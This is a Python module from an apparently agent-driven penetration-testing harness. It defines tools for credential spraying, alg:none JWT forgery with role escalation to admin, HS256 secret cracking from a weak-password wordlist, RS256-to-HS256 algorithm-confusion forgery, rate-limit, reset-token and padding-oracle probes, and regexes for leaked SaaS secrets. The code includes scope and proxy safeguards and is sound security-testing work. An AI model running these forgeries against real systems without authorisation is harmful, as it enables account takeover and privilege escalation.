"""Identity squad tools: credential testing and JWT forgery.

Deterministic plumbing recording to the blackboard; oracles decide the verdict.
All HTTP routes through the ScopedClient (proxy seam).
"""
from __future__ import annotations

import base64
import hashlib
import hmac as _hmac
import json
import math
import re
import secrets
from collections import Counter
from typing import Any, Optional
from urllib.parse import quote

from .. import tools as t
from ..httpc import OffScopeURLError, ScopeProxyRequiredError
from ..harness.toolbox import ToolContext, Toolbox
from ._surface import login_target, object_target, tagged_target
from .webexploit import _JWT_RE, _token_of  # shared JWT shape + "a token was issued" detector

# Bounded weak-secret wordlist for the HS256 JWT crack (§3.12). Offline HMAC comparison only;
# the recovered secret value is NEVER logged or returned — only whether one matched.
_JWT_WORDLIST = [
    "secret", "password", "changeme", "admin", "123456", "jwt_secret", "secretkey", "key",
    "test", "root", "passw0rd", "supersecret", "token", "my_secret", "your-256-bit-secret",
    "qwerty", "letmein", "secret123", "default", "vampi", "P@ssw0rd", "jwtsecret", "s3cr3t",
    "dev", "development", "production", "staging", "hmac", "signature", "private", "public",
    "12345678", "password123", "admin123", "secret_key", "app_secret", "flask_secret",
    "django-insecure", "changethis", "CHANGE_ME", "0000", "iloveyou", "welcome", "shadow",
]


def crack_hs256(token: str, wordlist: list[str]) -> Optional[int]:
    """Return the index of the wordlist entry that reproduces an HS256 token's signature, else
    None. Pure/offline: no network, no secret echoed. Only HS256 tokens are considered."""
    parts = (token or "").split(".")
    if len(parts) != 3:
        return None
    try:
        hdr = json.loads(_b64url_decode(parts[0]))
    except Exception:  # noqa: BLE001
        return None
    if str(hdr.get("alg", "")).upper() != "HS256":
        return None
    try:
        want = _b64url_decode(parts[2])
    except Exception:  # noqa: BLE001
        return None
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    for i, cand in enumerate(wordlist):
        mac = _hmac.new(cand.encode(), signing_input, hashlib.sha256).digest()
        if _hmac.compare_digest(mac, want):
            return i
    return None


# --------------------------------------------------------------------------- #
#  JWT algorithm confusion RS256 -> HS256 (§3.13). Dependency-free JWK -> PEM     #
#  (ASN.1 DER) so the server's PUBLIC key can be used as the HMAC secret. The     #
#  match is byte-exact, so we try the key in its common encodings.                #
# --------------------------------------------------------------------------- #
def _b64url_bytes(s: str) -> bytes:
    s = (s or "").strip()
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def _der_len(n: int) -> bytes:
    if n < 0x80:
        return bytes([n])
    out = bytearray()
    while n:
        out.insert(0, n & 0xFF)
        n >>= 8
    return bytes([0x80 | len(out)]) + bytes(out)


def _der_tlv(tag: int, val: bytes) -> bytes:
    return bytes([tag]) + _der_len(len(val)) + val


def _der_uint(b: bytes) -> bytes:
    b = b.lstrip(b"\x00") or b"\x00"
    if b[0] & 0x80:
        b = b"\x00" + b  # keep the integer positive
    return _der_tlv(0x02, b)


_RSA_ALG_ID = bytes.fromhex("300d06092a864886f70d0101010500")  # SEQUENCE{ rsaEncryption OID, NULL }


def _rsa_pkcs1_der(n: bytes, e: bytes) -> bytes:
    return _der_tlv(0x30, _der_uint(n) + _der_uint(e))  # RSAPublicKey SEQUENCE


def _rsa_spki_der(n: bytes, e: bytes) -> bytes:
    bitstr = _der_tlv(0x03, b"\x00" + _rsa_pkcs1_der(n, e))  # BIT STRING, 0 unused bits
    return _der_tlv(0x30, _RSA_ALG_ID + bitstr)  # SubjectPublicKeyInfo


def _pem(der: bytes, label: str) -> str:
    b64 = base64.b64encode(der).decode()
    body = "\n".join(b64[i:i + 64] for i in range(0, len(b64), 64))
    return f"-----BEGIN {label}-----\n{body}\n-----END {label}-----\n"


def _pem_byte_forms(pem_text: str) -> list[bytes]:
    """A PEM string in the byte encodings a server might hash: LF/CRLF, with/without a
    trailing newline. The HMAC-key match is byte-exact, so all are tried."""
    base = pem_text.rstrip("\n")
    return [
        (base + "\n").encode(), base.encode(),
        (base.replace("\n", "\r\n") + "\r\n").encode(), base.replace("\n", "\r\n").encode(),
    ]


def jwk_to_key_forms(n_b64url: str, e_b64url: str) -> list[bytes]:
    """RSA JWK (n,e) -> candidate HMAC-key byte forms: SPKI and PKCS#1 PEM (each in LF/CRLF,
    with/without trailing newline) plus the raw DER of each. Pure; no `cryptography` dep."""
    n, e = _b64url_bytes(n_b64url), _b64url_bytes(e_b64url)
    spki, pkcs1 = _rsa_spki_der(n, e), _rsa_pkcs1_der(n, e)
    forms: list[bytes] = []
    forms += _pem_byte_forms(_pem(spki, "PUBLIC KEY"))
    forms += _pem_byte_forms(_pem(pkcs1, "RSA PUBLIC KEY"))
    forms += [spki, pkcs1]
    return forms


def _forge_hs256(header_b64: str, payload_b64: str, key: bytes) -> str:
    signing = f"{header_b64}.{payload_b64}".encode()
    sig = base64.urlsafe_b64encode(_hmac.new(key, signing, hashlib.sha256).digest()).rstrip(b"=").decode()
    return f"{header_b64}.{payload_b64}.{sig}"


_JWKS_SEEDS = ["/jwks.json", "/.well-known/jwks.json", "/.well-known/openid-configuration/jwks",
               "/api/jwks", "/jwks"]
_PEM_SEEDS = ["/publickey", "/public.pem", "/key.pem", "/cert.pem", "/.well-known/public.pem"]

_ALGCONF_SCHEMA = {
    "type": "object",
    "properties": {
        "jwks_endpoint": {"type": "string", "description": "JWKS URL (optional; common paths tried)"},
        "pem_endpoint": {"type": "string", "description": "PEM public-key URL (optional)"},
        "protected_endpoint": {"type": "string", "description": "protected route to replay the forged token against"},
        "token": {"type": "string", "description": "a real RS256 token (optional; defaults to the session/captured token)"},
    },
    "additionalProperties": False,
}

_CRACK_SCHEMA = {
    "type": "object",
    "properties": {
        "token": {"type": "string", "description": "HS256 JWT to crack (optional; defaults to the bootstrapped session token or a captured JWT)"},
        "endpoint": {"type": "string"},
    },
    "additionalProperties": False,
}
_RATE_SCHEMA = {
    "type": "object",
    "properties": {
        "endpoint": {"type": "string"},
        "m": {"type": "integer", "minimum": 3, "maximum": 25},
        "valid_username": {"type": "string"},
        "valid_password": {"type": "string"},
    },
    "additionalProperties": False,
}

# SaaS-to-SaaS (non-human-identity) token shapes. Detection-only; a match is NEVER
# replayed against the issuing SaaS (that would send the credential off-box).
_NHI_PATTERNS = [
    ("slack", "bot-token", re.compile(r"xox[baprs]-[A-Za-z0-9\-]{10,}")),
    ("github", "pat", re.compile(r"gh[pousr]_[A-Za-z0-9]{36,}")),
    ("aws", "access-key", re.compile(r"AKIA[0-9A-Z]{16}")),
    ("stripe", "secret-key", re.compile(r"sk_live_[A-Za-z0-9]{24,}")),
    ("google", "oauth-token", re.compile(r"ya29\.[A-Za-z0-9_\-]{20,}")),
]


def scan_nhi_text(text: str) -> dict[str, Any]:
    """Pure helper (unit-testable): find the first SaaS-to-SaaS token in text."""
    for provider, kind, rx in _NHI_PATTERNS:
        m = rx.search(text)
        if m:
            return {"found": True, "provider": provider, "token_type": kind}
    return {"found": False, "provider": None, "token_type": None}

_LOGIN_SCHEMA = {
    "type": "object",
    "properties": {
        "email": {"type": "string", "description": "identity value (email or username) to try"},
        "password": {"type": "string"},
        "endpoint": {"type": "string", "description": "login route to POST to (optional; defaults to the discovered login surface)"},
    },
    "required": ["email", "password"],
    "additionalProperties": False,
}
_JWT_SCHEMA = {
    "type": "object",
    "properties": {"endpoint": {"type": "string", "description": "protected path to call with the forged token"}},
    "additionalProperties": False,
}
_NHI_SCHEMA = {
    "type": "object",
    "properties": {"path": {"type": "string", "description": "client bundle / response path to scan"}},
    "additionalProperties": False,
}


def _b64url_decode(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def _b64url_encode(obj: dict) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


_ERROR_MARKERS = ('"error"', "invalid token", "unauthorized", "jwt malformed",
                  "jwt expired", "forbidden")
_ERROR_ONLY_KEYS = {"error", "message", "status", "statuscode", "code"}


def _is_error_only_body(body: str) -> bool:
    """True when the body is just an error envelope — carries no protected data."""
    if not body:
        return False
    low = body.lower()
    try:
        obj = json.loads(body)
    except Exception:  # noqa: BLE001
        # Non-JSON body: treat as error-only if it reads like an error page.
        return any(m in low for m in _ERROR_MARKERS)
    if isinstance(obj, dict) and obj:
        if {k.lower() for k in obj.keys()} <= _ERROR_ONLY_KEYS:
            return True
        return False
    # Non-dict JSON (list/str/number) is not an authenticated resource body.
    return not bool(obj)


def _body_looks_authenticated(forged_body: str, legit_body: str,
                              legit_status: int, baseline_body: str) -> bool:
    """Forged response structurally carries authenticated data: it matches the legit
    (real-token) response shape, is not the unauthenticated baseline, and is not an
    error-only envelope (HIGH-13 13a — closes the HTTP-200-error false-confirm)."""
    if not forged_body or _is_error_only_body(forged_body):
        return False
    if forged_body == (baseline_body or ""):
        return False
    try:
        fobj = json.loads(forged_body)
    except Exception:  # noqa: BLE001
        fobj = None
    if legit_status == 200:
        try:
            lobj = json.loads(legit_body)
        except Exception:  # noqa: BLE001
            lobj = None
        if isinstance(fobj, dict) and isinstance(lobj, dict) and fobj:
            if "data" in lobj and "data" in fobj:
                return bool(fobj.get("data"))
            return len(set(fobj.keys()) & set(lobj.keys())) >= 1
        return False
    # No legit 200 reference available: require structured, non-error resource data in `data`
    # (dict or list — never a bare string like {"data": "please sign in"} or an error-only dict).
    if isinstance(fobj, dict):
        d = fobj.get("data")
        if isinstance(d, list):
            return len(d) > 0
        if isinstance(d, dict) and d:
            return not ({k.lower() for k in d.keys()} <= _ERROR_ONLY_KEYS)
    return False


# --------------------------------------------------------------------------- #
#  Predictable reset token (§3.14) and padding oracle (§3.15) — pure helpers.    #
# --------------------------------------------------------------------------- #
_TOKEN_FIELD_RE = re.compile(
    r'"(?:reset_token|token|reset|code|otp|key|nonce)"\s*:\s*"([^"]{6,})"', re.I)
_URL_TOKEN_RE = re.compile(r"[?&](?:token|reset_token|code|key)=([^&\s\"']{6,})", re.I)


def shannon_entropy(s: str) -> float:
    """Shannon entropy in bits per character."""
    if not s:
        return 0.0
    n = len(s)
    return -sum((c / n) * math.log2(c / n) for c in Counter(s).values())


def looks_sequential(tokens: list[str]) -> bool:
    """True when an embedded number advances by a constant non-zero step across tokens."""
    nums: list[int] = []
    for t in tokens:
        m = re.search(r"(\d{2,})", t or "")
        if m:
            nums.append(int(m.group(1)))
    if len(nums) < 2:
        return False
    step = nums[1] - nums[0]
    return step != 0 and all(nums[i + 1] - nums[i] == step for i in range(len(nums) - 1))


def _flip_byte(token: str, index_from_end: int) -> Optional[str]:
    """Flip one byte of a base64url/hex token, keeping its encoding, for the padding probe."""
    for decode, encode in (
        (lambda s: base64.urlsafe_b64decode(s + "=" * (-len(s) % 4)),
         lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()),
        (lambda s: base64.b64decode(s + "=" * (-len(s) % 4)),
         lambda b: base64.b64encode(b).decode()),
        (bytes.fromhex, lambda b: b.hex()),
    ):
        try:
            raw = bytearray(decode(token))
        except Exception:  # noqa: BLE001
            continue
        if len(raw) <= index_from_end:
            continue
        raw[-1 - index_from_end] ^= 0x01
        return encode(bytes(raw))
    return None


def classify_response_classes(samples: list[tuple[int, str]]) -> int:
    """Count distinguishable (status, normalised-body) classes among padding-probe responses."""
    classes = set()
    for status, body in samples:
        norm = re.sub(r"\s+", " ", (body or "")).strip()[:200]
        classes.add((status, norm))
    return len(classes)


_RESET_SCHEMA = {
    "type": "object",
    "properties": {
        "reset_endpoint": {"type": "string", "description": "password-reset request route"},
        "identity_field": {"type": "string", "description": "field naming the account (default 'email')"},
        "n": {"type": "integer", "minimum": 2, "maximum": 8, "description": "tokens to collect (default 5)"},
    },
    "additionalProperties": False,
}
_PADDING_SCHEMA = {
    "type": "object",
    "properties": {
        "endpoint": {"type": "string", "description": "route that decrypts a CBC token"},
        "token": {"type": "string", "description": "the base64/hex CBC token to tamper with"},
        "param": {"type": "string", "description": "query param carrying the token (default 'token')"},
        "samples": {"type": "integer", "minimum": 1, "maximum": 5,
                    "description": "requests per variant for latency medians (default 1)"},
    },
    "additionalProperties": False,
}


def register_identity_tools(tb: Toolbox) -> None:
    @tb.tool(
        "try_login",
        "Attempt a login with a specific email + password (default-credential / spray check). "
        "Records whether a session token was issued.",
        _LOGIN_SCHEMA,
    )
    async def _try_login(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        path, ident, pw_field = login_target(ctx, args)
        attempts = ctx.blackboard.setdefault("login_attempts", [])
        # Invalid-credential baseline (once) so the auth-success oracle can prove any token is
        # credential-dependent — not a session cookie issued to every caller.
        if not ctx.blackboard.get("_auth_baseline_done"):
            ctl = "rts-nouser-" + secrets.token_hex(4) + "@example.invalid"
            br, _ = await ctx.client.post(path, json={ident: ctl, pw_field: secrets.token_hex(8)})
            attempts.append({"label": "baseline:invalid-cred-control", "status": br.status_code,
                             "token": _token_of(br), "ex_index": len(ctx.client.log) - 1,
                             "baseline": True})
            ctx.blackboard["_auth_baseline_done"] = True
        r, _ = await ctx.client.post(path, json={ident: args["email"], pw_field: args["password"]})
        got = _token_of(r)
        attempts.append({
            "label": f"creds:{args['email']}", "status": r.status_code, "token": got,
            "ex_index": len(ctx.client.log) - 1,
        })
        ctx.blackboard["auth_target"] = f"POST {path}"
        return {"status": r.status_code, "token_obtained": got}

    @tb.tool(
        "jwt_none_forge",
        "Register+log in a disposable account, forge an alg:none JWT elevating role to admin, "
        "and call a protected endpoint with it. Records whether the forged token is accepted.",
        _JWT_SCHEMA,
    )
    async def _jwt_none(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        # Random local-part so concurrent runs never collide (HIGH-13 13a).
        email = f"rts_jwt_{secrets.token_hex(6)}@slice.local"
        pw = "Sl1ce!Pass123"
        await t.register(ctx.client, email, pw)
        sess, _ = await t.login(ctx.client, email, pw)

        parts = sess.token.split(".")
        try:
            payload = json.loads(_b64url_decode(parts[1]))
        except Exception:  # noqa: BLE001
            payload = {"data": {}}
        # Elevate role in BOTH nested- and flat-claim shapes so either JWT layout is covered.
        if isinstance(payload.get("data"), dict):
            payload["data"]["role"] = "admin"
        if "role" in payload or "data" not in payload:
            payload["role"] = "admin"
        forged = f"{_b64url_encode({'typ': 'JWT', 'alg': 'none'})}.{_b64url_encode(payload)}."

        # Protected endpoint to attack with the forged token: an explicit arg, else a
        # discovered object-id route, else this account's own basket (Juice-Shop default).
        endpoint = object_target(ctx, args, default_path=f"/rest/basket/{sess.basket_id}")
        # Unauthenticated baseline (no token): proves the endpoint is access-controlled.
        rb, _ = await ctx.client.get(endpoint)
        baseline_status, baseline_body = rb.status_code, rb.text
        # Forged alg:none token — this request is the proof exchange.
        r, _ = await ctx.client.get(endpoint, headers={"Authorization": f"Bearer {forged}"})
        forged_ex_index = len(ctx.client.log) - 1
        forged_body = r.text
        # Legit control with the REAL signed token: what an authenticated body looks like.
        legit_r, _ = await ctx.client.get(endpoint, headers={"Authorization": f"Bearer {sess.token}"})
        legit_status, legit_body = legit_r.status_code, legit_r.text

        forged_is_error_body = _is_error_only_body(forged_body)
        body_authenticated = _body_looks_authenticated(
            forged_body, legit_body, legit_status, baseline_body)
        accepted = (r.status_code == 200 and baseline_status in (401, 403)
                    and body_authenticated and not forged_is_error_body)
        ctx.blackboard["forged"] = {
            "status": r.status_code, "baseline_status": baseline_status,
            "accepted": accepted, "endpoint": f"GET {endpoint}",
            "ex_index": forged_ex_index,  # the forged request (the proof)
            "forged_is_error_body": forged_is_error_body,
            "body_authenticated": body_authenticated,
        }
        return {"status": r.status_code, "baseline_status": baseline_status,
                "accepted": accepted, "body_authenticated": body_authenticated}

    @tb.tool(
        "scan_nhi_token",
        "Fetch a client bundle / response and scan it for an exposed SaaS-to-SaaS "
        "(non-human-identity) token (Slack / GitHub / AWS / Stripe / Google). Detection-only: "
        "a token found is NEVER replayed against its issuing service.",
        _NHI_SCHEMA,
    )
    async def _nhi(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        path = tagged_target(ctx, args, tag="client_bundle", default="/main.js")
        try:
            r, _ = await ctx.client.get(path)
            text, status = r.text, r.status_code
        except (ScopeProxyRequiredError, OffScopeURLError):
            raise  # fail closed on scope/proxy policy errors — never swallow into found=False
        except Exception as e:  # noqa: BLE001
            ctx.blackboard["nhi"] = {"found": False, "error": str(e)}
            return {"found": False}
        hit = scan_nhi_text(text)
        hit.update({"source": f"GET {path}", "status": status,
                    "ex_index": len(ctx.client.log) - 1, "live_pivot": False})
        ctx.blackboard["nhi"] = hit
        # never echo the token itself back to the LLM — only its provider/shape
        return {"found": hit["found"], "provider": hit.get("provider"),
                "token_type": hit.get("token_type"), "status": status}

    @tb.tool(
        "jwt_crack_probe",
        "Take an HS256 JWT (the bootstrapped session token, an explicit token, or one captured in a "
        "recorded response) and attempt to recover its signing secret from a bounded embedded "
        "wordlist by offline HMAC comparison. Records only whether a secret matched — never its value.",
        _CRACK_SCHEMA,
    )
    async def _jwt_crack(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        token = (args.get("token") or "").strip()
        if not token:
            auth = ctx.client.default_headers.get("Authorization", "") or ""
            if auth.lower().startswith("bearer "):
                token = auth[7:].strip()
        if not token:
            for ex in reversed(ctx.client.log):
                m = _JWT_RE.search(ex.response_body or "")
                if m:
                    token = m.group(0)
                    break
        if not token:
            ctx.blackboard["jwt_crack"] = {"cracked": False, "tried": 0, "error": "no JWT available"}
            return {"cracked": False, "reason": "no token available"}
        # Point evidence at the exchange that issued/carried the token (a real proof exchange).
        ex_index = None
        for i, ex in enumerate(ctx.client.log):
            if token in (ex.response_body or "") or token in (ex.request_headers.get("authorization", "") or ""):
                ex_index = i
        hit = crack_hs256(token, _JWT_WORDLIST)
        rec: dict[str, Any] = {"cracked": hit is not None, "tried": len(_JWT_WORDLIST),
                               "ex_index": ex_index,
                               "endpoint": (ctx.blackboard.get("session") or {}).get("login_path")}
        if hit is not None:
            rec["secret_len"] = len(_JWT_WORDLIST[hit])
        ctx.blackboard["jwt_crack"] = rec
        return {"cracked": rec["cracked"], "tried": rec["tried"]}

    @tb.tool(
        "rate_probe",
        "Send up to M rapid failed logins to the discovered login route and check for throttling "
        "(HTTP 429/423). If a valid credential is supplied, also verify a correct login still "
        "succeeds unthrottled afterwards. Records statuses for the no-rate-limit oracle. Bounded M<=25.",
        _RATE_SCHEMA,
    )
    async def _rate(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        path, ident, pw_field = login_target(ctx, args)
        try:
            m = max(3, min(int(args.get("m", 15)), 25))
        except (TypeError, ValueError):
            m = 15
        statuses: list[int] = []
        for _ in range(m):
            try:
                r, _ = await ctx.client.post(
                    path, json={ident: "rts-nouser-" + secrets.token_hex(4) + "@x.invalid",
                                pw_field: secrets.token_hex(6)})
                statuses.append(r.status_code)
            except (ScopeProxyRequiredError, OffScopeURLError):
                raise
            except Exception:  # noqa: BLE001
                statuses.append(-1)
        final_login_ok = False
        if args.get("valid_username") and args.get("valid_password"):
            try:
                vr, _ = await ctx.client.post(
                    path, json={ident: args["valid_username"], pw_field: args["valid_password"]})
                final_login_ok = bool(_token_of(vr))
            except (ScopeProxyRequiredError, OffScopeURLError):
                raise
            except Exception:  # noqa: BLE001
                final_login_ok = False
        ctx.blackboard["rate_probe"] = {"statuses": statuses, "path": f"POST {path}",
                                        "final_login_ok": final_login_ok,
                                        "ex_index": len(ctx.client.log) - 1}
        return {"attempts": len(statuses), "throttled": any(s in (429, 423) for s in statuses)}

    @tb.tool(
        "jwt_alg_confusion_probe",
        "JWT RS256->HS256 algorithm-confusion probe: fetch the server's RSA public key (JWKS or PEM), "
        "rewrite a real token to HS256, elevate a claim, and sign it with the public key bytes (tried "
        "in common encodings), then replay against a protected route. Reuses the forged-token-accept "
        "proof: forged token accepted (2xx authenticated body) while the unauth baseline is denied.",
        _ALGCONF_SCHEMA,
    )
    async def _jwt_alg_confusion(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        token = (args.get("token") or "").strip()
        if not token:
            auth = ctx.client.default_headers.get("Authorization", "") or ""
            if auth.lower().startswith("bearer "):
                token = auth[7:].strip()
        if not token:
            for ex in reversed(ctx.client.log):
                m = _JWT_RE.search(ex.response_body or "")
                if m:
                    token = m.group(0)
                    break
        parts = token.split(".")
        if len(parts) != 3:
            return {"executed": False, "reason": "no RS256 token available"}
        try:
            hdr = json.loads(_b64url_decode(parts[0]))
            payload = json.loads(_b64url_decode(parts[1]))
        except Exception:  # noqa: BLE001
            return {"executed": False, "reason": "token not decodable"}
        if str(hdr.get("alg", "")).upper() not in ("RS256", "RS384", "RS512", "PS256"):
            return {"executed": False, "reason": f"token alg {hdr.get('alg')!r} is not RSA (N/A)"}

        key_forms: list[bytes] = []
        for ep in ([args["jwks_endpoint"]] if args.get("jwks_endpoint") else _JWKS_SEEDS):
            try:
                r, _ = await ctx.client.get(ep)
            except (ScopeProxyRequiredError, OffScopeURLError):
                raise
            except Exception:  # noqa: BLE001
                continue
            if r.status_code != 200:
                continue
            try:
                data = json.loads(r.text)
            except Exception:  # noqa: BLE001
                continue
            cand = data.get("keys") if isinstance(data, dict) and isinstance(data.get("keys"), list) \
                else ([data] if isinstance(data, dict) else [])
            for k in cand:
                if isinstance(k, dict) and k.get("kty") == "RSA" and k.get("n") and k.get("e"):
                    key_forms += jwk_to_key_forms(k["n"], k["e"])
            if key_forms:
                break
        if not key_forms:
            for ep in ([args["pem_endpoint"]] if args.get("pem_endpoint") else _PEM_SEEDS):
                try:
                    r, _ = await ctx.client.get(ep)
                except (ScopeProxyRequiredError, OffScopeURLError):
                    raise
                except Exception:  # noqa: BLE001
                    continue
                if r.status_code == 200 and "BEGIN" in r.text and "PUBLIC KEY" in r.text:
                    key_forms += _pem_byte_forms(r.text)
                    break
        if not key_forms:
            return {"executed": False, "reason": "no public key found (JWKS/PEM)"}

        # Elevate role in both nested- and flat-claim shapes, then forge HS256.
        if isinstance(payload.get("data"), dict):
            payload["data"]["role"] = "admin"
        if "role" in payload or "data" not in payload:
            payload["role"] = "admin"
        new_hdr = dict(hdr)
        new_hdr["alg"] = "HS256"
        header_b64, payload_b64 = _b64url_encode(new_hdr), _b64url_encode(payload)

        endpoint = args.get("protected_endpoint") or object_target(ctx, args, default_path="/")
        rb, _ = await ctx.client.get(endpoint)
        baseline_status, baseline_body = rb.status_code, rb.text
        legit_r, _ = await ctx.client.get(endpoint, headers={"Authorization": f"Bearer {token}"})
        legit_status, legit_body = legit_r.status_code, legit_r.text

        best: Optional[dict[str, Any]] = None
        for key in key_forms:
            forged = _forge_hs256(header_b64, payload_b64, key)
            r, _ = await ctx.client.get(endpoint, headers={"Authorization": f"Bearer {forged}"})
            fidx, fbody = len(ctx.client.log) - 1, r.text
            is_err = _is_error_only_body(fbody)
            authed = _body_looks_authenticated(fbody, legit_body, legit_status, baseline_body)
            accepted = (r.status_code == 200 and baseline_status in (401, 403)
                        and authed and not is_err)
            rec = {"status": r.status_code, "baseline_status": baseline_status, "accepted": accepted,
                   "endpoint": f"GET {endpoint}", "ex_index": fidx,
                   "forged_is_error_body": is_err, "body_authenticated": authed}
            if accepted:
                best = rec
                break
            if best is None:
                best = rec
        ctx.blackboard["forged"] = best
        return {"accepted": best.get("accepted"), "baseline_status": best.get("baseline_status"),
                "key_forms_tried": len(key_forms)}

    @tb.tool(
        "reset_token_probe",
        "Collect several password-reset tokens for disposable accounts and measure their entropy, "
        "length and sequential structure, so the oracle can flag a predictable reset token "
        "(low-entropy/sequential -> potential; a derivable-and-accepted token -> confirmed).",
        _RESET_SCHEMA,
    )
    async def _reset_token(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        endpoint = args.get("reset_endpoint") or "/users/v1/reset"
        ident = args.get("identity_field") or "email"
        try:
            n = max(2, min(int(args.get("n", 5)), 8))
        except (TypeError, ValueError):
            n = 5
        tokens: list[str] = []
        for _ in range(n):
            acct = "rts_" + secrets.token_hex(5) + "@rts.local"
            try:
                r, _ = await ctx.client.post(endpoint, json={ident: acct})
            except (ScopeProxyRequiredError, OffScopeURLError):
                raise
            except Exception:  # noqa: BLE001
                continue
            m = _TOKEN_FIELD_RE.search(r.text) or _URL_TOKEN_RE.search(r.text)
            if m:
                tokens.append(m.group(1))
        if not tokens:
            ctx.blackboard["reset_tokens"] = {"tokens": [], "derivable_used": False,
                                              "endpoint": f"POST {endpoint}"}
            return {"collected": 0, "reason": "no reset token leaked in responses"}
        ctx.blackboard["reset_tokens"] = {
            "tokens": tokens, "derivable_used": False,
            "min_entropy": round(min(shannon_entropy(t) for t in tokens), 2),
            "max_len": max(len(t) for t in tokens),
            "sequential": looks_sequential(tokens),
            "endpoint": f"POST {endpoint}", "ex_index": len(ctx.client.log) - 1,
        }
        return {"collected": len(tokens), "sequential": ctx.blackboard["reset_tokens"]["sequential"]}

    @tb.tool(
        "padding_oracle_probe",
        "Padding-oracle detection: send an unmodified CBC token (control), one with the last "
        "ciphertext byte flipped (padding error) and one with an early byte flipped (content error), "
        "so the oracle can detect whether the responses fall into distinguishable classes.",
        _PADDING_SCHEMA,
    )
    async def _padding_oracle(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        endpoint = args.get("endpoint") or object_target(ctx, args, default_path="/")
        token = (args.get("token") or "").strip()
        param = args.get("param") or "token"
        if not token:
            ctx.blackboard["padding"] = {"classes": 0, "decrypted_ok": False,
                                         "endpoint": f"GET {endpoint}"}
            return {"classes": 0, "reason": "no CBC token supplied"}
        last_flip = _flip_byte(token, 0)
        early_flip = _flip_byte(token, max(8, len(token) // 3))
        variants = [("control", token)]
        if last_flip:
            variants.append(("last_byte", last_flip))
        if early_flip:
            variants.append(("early_byte", early_flip))
        sep = "&" if "?" in endpoint else "?"
        samples: list[tuple[int, str]] = []
        for _label, tok in variants:
            try:
                r, _ = await ctx.client.get(f"{endpoint}{sep}{quote(param)}={quote(tok)}")
                samples.append((r.status_code, r.text))
            except (ScopeProxyRequiredError, OffScopeURLError):
                raise
            except Exception:  # noqa: BLE001
                continue
        classes = classify_response_classes(samples)
        ctx.blackboard["padding"] = {"classes": classes, "decrypted_ok": False,
                                     "endpoint": f"GET {endpoint}", "ex_index": len(ctx.client.log) - 1}
        return {"classes": classes, "variants": len(variants)}
